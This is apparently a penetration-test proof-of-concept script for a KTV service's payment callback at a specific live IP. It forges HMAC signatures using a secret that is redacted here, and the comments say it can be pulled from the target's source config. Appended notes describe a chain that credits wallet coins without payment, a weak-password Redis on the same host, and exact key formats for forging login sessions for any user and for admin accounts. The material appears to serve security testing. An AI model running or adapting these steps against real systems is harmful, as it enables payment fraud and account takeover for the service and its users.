#!/usr/bin/env python3
# KTV /service/api/mine/v1/recharge-order-callback 签名伪造判据脚本
#
# 目的：只做「验签是否可离线伪造」的判据，不建单、不入账。
#   用一条必然不存在的订单号打过去：
#     正确签名 -> {"code":5017,"msg":"充值订单不存在！"}   <= 已越过验签与 IP 白名单
#     空签名   -> {"code":2006,"msg":"请求参数非法"}
#     错签名   -> {"code":2007,"msg":"验签失败，非法的签名"}
#   三者齐全才算证明「密钥可从源码离线取得并自算」，而不是接口裸奔。
#
# 依赖：仅标准库。有系统代理时先 unset http_proxy https_proxy all_proxy。

import hashlib
import hmac
import json
import sys
import time
import uuid
import urllib.error
import urllib.request

BASE = "http://34.96.162.216:8011"
PATH = "/service/api/mine/v1/recharge-order-callback"

# 取自目标源码 application.yml:
#   app.recharge-callback.sign-secret      = <REDACTED>   (48 字符，明文硬编码、全实例固定)
#   app.recharge-callback.ip-whitelist-enabled = false
# 本条目按规约脱敏；复现时到目标源码仓 src/main/resources/application*.yml 取原值。
SECRET = "<REDACTED>"


def sign(canonical: str) -> str:
    return hmac.new(SECRET.encode("utf-8"), canonical.encode("utf-8"), hashlib.sha256).hexdigest()


def build(order_number, channel_trade_no, status, amount, ts, nonce):
    # 照源码 buildCallbackCanonicalText：orderNumber|channelTradeNo|STATUS|amountUsdt|timestamp|nonce
    canonical = "|".join([order_number, channel_trade_no, status, str(amount), str(ts), nonce])
    return canonical, {
        "orderNumber": order_number,
        "channelTradeNo": channel_trade_no,
        "status": status,
        "amountUsdt": amount,
        "timestamp": ts,
        "nonce": nonce,
        "sign": sign(canonical),
    }


def post(body, timeout=15):
    req = urllib.request.Request(
        BASE + PATH,
        data=json.dumps(body).encode("utf-8"),
        method="POST",
        headers={"Content-Type": "application/json"},
    )
    try:
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001
        return None, "ERR %r" % (e,)


if __name__ == "__main__":
    nonce = "artx" + uuid.uuid4().hex[:10]
    ts = int(time.time())
    order_number = "CZ" + "0" * 31          # 必然不存在；真实单号形态为 CZ + 31 位数字
    channel_trade_no = "ARTX" + uuid.uuid4().hex[:10].upper()

    canonical, body = build(order_number, channel_trade_no, "SUCCESS", 10, ts, nonce)
    print("[0] canonical :", canonical)
    print("[0] sign      :", body["sign"])

    print("[1] 正确签名 :", post(body))

    b = dict(body); b["sign"] = ""
    print("[2] 空签名   :", post(b))

    b = dict(body); b["sign"] = "deadbeef" * 8
    print("[3] 错签名   :", post(b))

    b = dict(body); b.pop("timestamp")
    print("[4] 缺 timestamp:", post(b))

# 判读：
#   [1] code=5017 且 [2] code=2006 且 [3] code=2007  -> 验签真实存在，且密钥可离线自算 => 成立
#   [1] code=5017 而 [2][3] 也 5017                -> 接口根本无验签（另一种缺陷，另记）
#   [1] code=2007                                   -> SECRET/canonical 形态不对，先核对 yml 与 amountUsdt 格式
#   [1] 400「签名校验失败」                          -> 打到了外层请求签名过滤器，说明该实例 exclude-paths 未放行

# ============================================================================
# 附：入账链（源码判定，未实际执行）
#   1) 匿名创建充值单          -> order.state = 1
#   2) POST recharge-transfer-completed
#        WebsiteRechargeCenterServiceImpl.rechargeTransferCompleted
#        仅 validateRecordCanConfirm(state==1)，不核验任何转账凭证 -> state = 2
#   3) 本回调 SUCCESS
#        WalletRechargeRecordServiceImpl.processRechargeCallbackSuccessFlow
#        要求 state == 2 且 amountUsdt == orderTotalAmount
#        -> updateOrderStateToSuccessById(2 -> 3)
#           + addGoldCoinByWalletId(...)
#           + grantRechargeBonus(...)
#   即：无真实支付即可把金币计入钱包。
#
# 附：同一实例的会话存储面（同 finding 合并证据，属另一条利用路径）
#   Redis 34.96.162.216:6379 仅弱口令保护（口令取自 gpt-ktv-admin 仓 application-dev.yml，
#   亦可由 Jasypt 主密码离线解出），详见 kb#39567。
#   Sa-Token 1.45.0（sa-token-redis-template，token-name=Authorization，无 JWT 插件，uuid 风格）：
#     Authorization:login:token:<token>       -> loginId
#     Authorization:login:session:<loginId>   -> SaSession JSON
#     LIVE_KTV:api:sign:<sha256hex(token)>    -> 该会话的请求签名密钥
#   写齐上述键族即可为任意 userId 铸造登录态（RSA 私钥只用于 JWE 传输层，不参与身份签发）。
#   实测：自造 token 调 /service/api/mine/v1/get-wallet-balance -> HTTP 200
#         {"code":200,"msg":"成功","data":{"walletId":9,"userId":1015,"balance":0.0,...}}
#         随机令牌（缺会话键）-> {"code":3011,"msg":"未登录或登录无效"}
#         把 sign 键改坏 -> 400「签名校验失败」（证明 sign 键确被服务端读取）
#   db0 同实例另有 login_tokens（超管 permissions=*:*:*）与 app:token / admin:token JWT，
#   同机理可扩到管理后台。
#   相关条目：kb#39567（Redis 口令）、kb#39782（/v3/api-docs 未授权）、kb#39785（sys_user admin123）。